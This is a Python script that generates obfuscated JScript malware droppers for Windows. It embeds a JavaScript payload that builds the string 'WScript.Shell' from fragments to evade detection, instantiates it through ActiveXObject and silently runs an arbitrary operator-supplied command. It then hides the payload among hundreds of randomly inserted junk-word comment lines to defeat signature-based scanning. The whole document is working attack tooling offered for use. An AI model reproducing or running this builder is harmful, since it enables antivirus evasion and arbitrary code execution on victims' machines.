import sys
import argparse
import random
import os

JS_LOADER_TEMPLATE = "loader.js"
JUNK_WORDLIST = "random-words.txt"
TEMP_FILENAME = "temp.txt"
COMMAND_PLACEHOLDER = "INSERT_CMDLINE"

js_blob_1 = """function changeView() {
    var change;  
    try {
        ViewSize = "ell"
        ViewImage = "ipt.Sh"
        ViewText = "WScr"
        allView = ViewText + ViewImage + ViewSize
        modify = new ActiveXObject(allView);
        modify.Run("INSERT_CMDLINE");
    } catch (e) {
        
    }
}
changeView();
"""

def obfuscate(infile, outfile):
    original_script = open(infile, "r")
    loader_file = open(JS_LOADER_TEMPLATE, "r")
    obfuscated_file = open(outfile, "w")

    Lines = original_script.readlines()

    for line in Lines:
        newLine = "////" + line + '\n'
        obfuscated_file.write(newLine)

    LoaderLines = loader_file.readlines()

    for line in LoaderLines:
        obfuscated_file.write(line)

    original_script.close()
    obfuscated_file.close()
    loader_file.close()

def joinRandomJunk(infile):
    with open(infile) as f:
        junk_content = f.read().splitlines()
    final_content = "// "
    for i in range(0, random.randint(1, 50)):
        final_content += junk_content[random.randint(0, 1000)]
        final_content += " "

    final_content += "\n"

    return final_content

def insert_junk(outfile):
    original_content = open(outfile, "r").readlines()

    for i in range(0, random.randint(500, 1000)):
        original_content.insert(random.randint(0, len(original_content) - 1), joinRandomJunk(JUNK_WORDLIST))

    with open(outfile, "w") as f:
        content = "".join(original_content)
        f.write(content)


def main():
    parser = argparse.ArgumentParser()
    #parser.add_argument('-i', '--infile', help='Specify input filename', required=True)
    parser.add_argument('-c', '--command', help='Specify Windows command to be executed.', required=True)
    parser.add_argument('-o', '--outfile', help='Specify output filename', required=True)
    args = parser.parse_args()

    js_content = js_blob_1.replace(COMMAND_PLACEHOLDER, args.command)

    with open(TEMP_FILENAME, "w") as f:
        f.write(js_content)

    obfuscate(TEMP_FILENAME, args.outfile)
    insert_junk(args.outfile)

    os.remove(TEMP_FILENAME)

if __name__ == '__main__':
    main()